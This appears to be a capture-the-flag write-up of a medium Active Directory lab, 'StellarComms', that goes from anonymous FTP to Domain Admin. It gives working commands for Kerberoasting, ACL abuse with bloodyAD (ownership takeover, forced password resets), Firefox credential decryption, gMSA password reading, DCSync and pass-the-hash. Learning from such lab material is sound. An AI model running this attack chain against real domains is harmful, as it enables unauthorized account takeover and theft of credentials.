# Hack Smarter: StellarComms (Medium) Writeup

**Platform:** Hack Smarter | **Difficulty:** Medium | **Type:** Active Directory | **Completed:** 29 Dec 2026 | **Verified completion:** https://www.hacksmarter.org/completion/9c082d94f64cdb94

StellarComms is a single domain controller box that starts with an anonymous FTP share leaking an onboarding guide. The guide hands you a default password that still works on a real account. From there it is a four-stage ACL chain: a WriteOwner over a group, that group's ForceChangePassword over a user, saved Firefox creds for a third user, and a WriteDacl that finally gives you an account allowed to read a gMSA password. The gMSA has replication rights, so the last move is a Kerberos DCSync for the Administrator hash.

## Target

- **DC-STELLAR.stellarcomms.local** (`stellarcomms.local`), Windows Server 2019 Build 17763. FTP, DNS, Kerberos, LDAP/LDAPS, SMB, WinRM and the usual DC stack all on this one host.
- Start: anonymous FTP and the username `junior.analyst`, no password yet. VPN only.
- Goal: user flag and root flag (Domain Admin).

The box was at `10.1.209.228` and I was on the VPN. Swap the IP for yours everywhere.

## 1. Recon

Full TCP scan across all ports, then read off the service list.

```bash
nmap -p- --min-rate 1000 -Pn 10.1.209.228 -oN all_ports.txt
```

![nmap full port scan of the DC](images/01-nmap.png)

Standard DC fingerprint with one thing that stands out at the top: **FTP on 21**. Everything else is the AD stack (DNS, Kerberos, LDAP, SMB, WinRM).

## 2. Anonymous FTP loot

FTP allows anonymous, so log in with `anonymous` and an empty password, flip to binary, and pull everything.

```bash
ftp 10.1.209.228
# anonymous / <blank>
binary
ls
cd Docs ; ls ; mget *
```

![anonymous FTP login and the Docs folder](images/02-ftp-docs.png)

Three folders: Docs, IT and Pics. Docs has the interesting stuff, a pile of PDFs plus `Transmission_Schedule.txt` and `Stellar_UserGuide.pdf`. IT just has a Firefox installer, and Pics is a few satellite images, nothing useful there.

![the IT folder with the Firefox installer](images/03-ftp-it.png)
![the Pics folder](images/04-ftp-pics.png)

The two text leads are the schedule note and the user guide. The schedule points at a web app, `portal.stellarcomms.local`, and tells users to authenticate there before uplink. The user guide is the real find: it is an onboarding notice that spells out the **default password handed to every new user**.

```bash
cat Transmission_Schedule.txt
cat Stellar_UserGuide.txt
```

![the user guide showing the default password](images/05-userguide.png)

Default password is **Galaxy123!**, and the notice even says new users are supposed to change it on first login. Somebody clearly did not.

## 3. Validate junior.analyst and enumerate the domain

The default password works for `junior.analyst`.

```bash
nxc smb 10.1.209.228 -u junior.analyst -p '<default_pass>'
```

![nxc confirming junior.analyst with the default password](images/06-nxc-junior.png)

Valid. Now the standard sweep, users, password policy, and shares.

```bash
nxc smb 10.1.209.228 -u junior.analyst -p '<default_pass>' --users
nxc smb 10.1.209.228 -u junior.analyst -p '<default_pass>' --pass-pol
nxc smb 10.1.209.228 -u junior.analyst -p '<default_pass>' --shares
```

![domain users](images/07-nxc-users.png)
![password policy](images/08-pass-pol.png)
![share list](images/09-shares.png)

Seven accounts worth noting: `junior.analyst`, `ops.controller`, `astro.researcher`, `eng.payload`, plus the built-ins. Shares are all default (no custom share to loot), so this is going to be an ACL game, not a share-hunt.

Over to LDAP for AS-REP and Kerberoasting.

```bash
nxc ldap 10.1.209.228 -u junior.analyst -p '<default_pass>' --asreproast asrep.out
nxc ldap 10.1.209.228 -u junior.analyst -p '<default_pass>' --kerberoasting kerb.out
```

![asreproast finds nothing](images/10-asreproast.png)
![kerberoasting returns SATLINK-SERVICE$](images/11-kerberoast.png)

No AS-REP roastable accounts. Kerberoasting returns exactly one hash, for **SATLINK-SERVICE$**.

Here is my first rabbit hole. I threw that hash straight at hashcat. The ticket is etype 18 (AES256) so it needs mode 19700, and after ten minutes it had done 15 percent with zero hits.

```bash
hashcat -m 19700 kerb.out /usr/share/wordlists/rockyou.txt
```

![hashcat making no progress on the gMSA ticket](images/12-hashcat.png)

The tell is the `$` on the account name. SATLINK-SERVICE$ is a **gMSA**, its password is a 240-byte value the DC generates and rotates, so there is nothing in rockyou to find. You do not crack a gMSA, you read it through an ACL. I quit hashcat and moved on. That account comes back at the very end.

## 4. BloodHound

Collect with junior.analyst and open it up.

```bash
bloodhound-python -c All -d stellarcomms.local -u junior.analyst -p '<default_pass>' -dc dc-stellar.stellarcomms.local -ns 10.1.209.228 --zip
```

![bloodhound-python collection finishing](images/13-bloodhound-collect.png)

## 5. Pivot 1: WriteOwner on StellarOps-Control to ops.controller

junior.analyst has one piece of outbound control, **WriteOwner on the group `StellarOps-Control`**.

![bloodhound showing junior.analyst WriteOwner on StellarOps-Control](images/14-bh-junior-writeowner.png)

WriteOwner on a group is a three-step move. Take ownership, grant yourself full control, then add yourself as a member.

```bash
bloodyAD --host 10.1.209.228 -d stellarcomms.local -u junior.analyst -p '<default_pass>' set owner StellarOps-Control junior.analyst
bloodyAD --host 10.1.209.228 -d stellarcomms.local -u junior.analyst -p '<default_pass>' add genericAll StellarOps-Control junior.analyst
bloodyAD --host 10.1.209.228 -d stellarcomms.local -u junior.analyst -p '<default_pass>' add groupMember StellarOps-Control junior.analyst
```

![taking ownership of the group](images/15-set-owner.png)
![granting genericAll on the group](images/16-genericall-group.png)
![adding junior.analyst to the group](images/17-add-member.png)

Why bother joining the group? Because the group itself is what holds the next right. BloodHound shows **StellarOps-Control has ForceChangePassword on `ops.controller`**, so I need to be inside the group to use it.

![bloodhound showing StellarOps-Control ForceChangePassword on ops.controller](images/18-bh-forcechange.png)

Now reset ops.controller and confirm the new password.

```bash
bloodyAD --host 10.1.209.228 -d stellarcomms.local -u junior.analyst -p '<default_pass>' set password ops.controller '<new_pass>'
nxc smb 10.1.209.228 -u ops.controller -p '<new_pass>'
```

![resetting ops.controller and validating](images/19-reset-opscontroller.png)

## 6. ops.controller: WinRM and the user flag

ops.controller is in Remote Management Users, so WinRM straight in.

```bash
evil-winrm -i 10.1.209.228 -u ops.controller -p '<new_pass>'
whoami /all
type C:\Users\ops.controller\Desktop\user.txt
```

![whoami /all as ops.controller](images/20-whoami-ops.png)
![reading the user flag over WinRM](images/21-user-flag.png)

**User flag captured.** whoami shows nothing special privilege-wise, so the escalation is going to come from something on disk, not a token trick.

## 7. Cred theft: Firefox profile to astro.researcher

Poking around ops.controller's home, the Desktop has a Firefox installer and the profile exists under AppData. Firefox stores saved logins in `logins.json` encrypted with keys in `key4.db`, so I grab both plus `cert9.db`.

```powershell
dir C:\Users\ops.controller
cd C:\Users\ops.controller\AppData\Roaming\Mozilla\Firefox\Profiles\v8mn7ijj.default-esr
dir
download logins.json
download key4.db
download cert9.db
```

![ops.controller home and desktop](images/22-opscontroller-dirs.png)
![the Firefox directory in AppData](images/23-firefox-dir.png)
![the default-esr profile with logins.json and key4.db](images/24-firefox-profile.png)
![downloading the Firefox credential files](images/25-download-firefox.png)

Decrypt the profile locally with firefox_decrypt.

```bash
python3 firefox_decrypt.py ~/hsm/stella
```

![firefox_decrypt revealing astro.researcher creds](images/26-firefox-decrypt.png)

Out comes a saved login for **portal.stellarcomms.local**, which is the web app the FTP note mentioned: `astro.researcher` with password **Cosmos@42**. Validate it.

```bash
nxc smb 10.1.209.228 -u astro.researcher -p '<astro_pass>'
```

![nxc confirming astro.researcher](images/27-nxc-astro.png)

## 8. Pivot 3: WriteDacl on eng.payload

astro.researcher has **WriteDacl on `eng.payload`**.

![bloodhound showing astro.researcher WriteDacl on eng.payload](images/28-bh-astro-writedacl.png)

WriteDacl lets me write a new ACE, so grant genericAll and then reset the password.

```bash
bloodyAD --host 10.1.209.228 -d stellarcomms.local -u astro.researcher -p '<astro_pass>' add genericAll eng.payload astro.researcher
bloodyAD --host 10.1.209.228 -d stellarcomms.local -u astro.researcher -p '<astro_pass>' set password eng.payload '<new_pass>'
```

![granting genericAll and resetting eng.payload](images/29-reset-engpayload.png)

## 9. Pivot 4: eng.payload reads the gMSA

This is where SATLINK-SERVICE$ comes back. eng.payload has **ReadGMSAPassword on SATLINK-SERVICE$**, the exact account I wasted time trying to crack earlier.

![bloodhound showing eng.payload ReadGMSAPassword on SATLINK-SERVICE$](images/30-bh-readgmsa.png)

Read the managed password with NetExec. It hands back the NT hash directly.

```bash
nxc ldap 10.1.209.228 -u eng.payload -p '<new_pass>' --gmsa
```

![reading the gMSA NT hash](images/31-gmsa-read.png)

`PrincipalsAllowedToReadPassword` lists eng.payload, which is why this works, and the NT hash for SATLINK-SERVICE$ comes straight out.

## 10. DCSync as the gMSA (Kerberos, not NTLM)

SATLINK-SERVICE$ has replication rights, so it can DCSync. My first attempt passed the hash over NTLM and it died.

```bash
impacket-secretsdump -just-dc-user Administrator 'stellarcomms.local/SATLINK-SERVICE$'@10.1.209.228 -hashes :<satlink_nt>
```

![secretsdump over NTLM failing with STATUS_LOGON_FAILURE](images/32-secretsdump-fail.png)

`STATUS_LOGON_FAILURE`. This account does not want to authenticate over NTLM here, so switch to Kerberos. Request a TGT with the hash first.

```bash
impacket-getTGT stellarcomms.local/'SATLINK-SERVICE$' -hashes :<satlink_nt> -dc-ip 10.1.209.228
```

![requesting a TGT for the gMSA](images/33-gettgt.png)

Kerberos is picky about clock skew, and my Kali was off from the DC, so sync the time first or the ticket gets rejected.

```bash
sudo ntpdate 10.1.209.228
```

![ntpdate syncing the clock to the DC](images/34-ntpdate.png)

Now re-request the ticket, point KRB5CCNAME at it, and run secretsdump with `-k`.

```bash
impacket-getTGT stellarcomms.local/'SATLINK-SERVICE$' -hashes :<satlink_nt> -dc-ip 10.1.209.228
export KRB5CCNAME='SATLINK-SERVICE$.ccache'
impacket-secretsdump -k -no-pass -just-dc-user Administrator 'stellarcomms.local/SATLINK-SERVICE$'@dc-stellar.stellarcomms.local
```

![secretsdump over Kerberos dumping the Administrator hash](images/35-dcsync.png)

That dumps the **Administrator NT hash**.

## 11. Administrator and the root flag

Pass the hash into WinRM as Administrator.

```bash
evil-winrm -i 10.1.209.228 -u Administrator -H <admin_nt>
type C:\Users\Administrator\Desktop\root.txt
```

![reading the root flag as Administrator](images/36-root-flag.png)

**Root flag captured.** Administrator on the DC is full domain compromise.

## Flags

- User: `FLAG[<user_flag>]`
- Root: `FLAG[<root_flag>]`

## Summary

Foothold was a default password leaked in an onboarding guide sitting on anonymous FTP. From junior.analyst it was a pure ACL chain: WriteOwner to own and join StellarOps-Control, which had ForceChangePassword on ops.controller (user flag), then saved Firefox creds for astro.researcher, a WriteDacl to take over eng.payload, and finally eng.payload reading the SATLINK-SERVICE$ gMSA. That gMSA had replication rights, so a Kerberos DCSync gave up the Administrator hash. The two time sinks were trying to crack a gMSA ticket that can never be cracked, and forgetting Kerberos needs the clock in sync before the ticket will work.
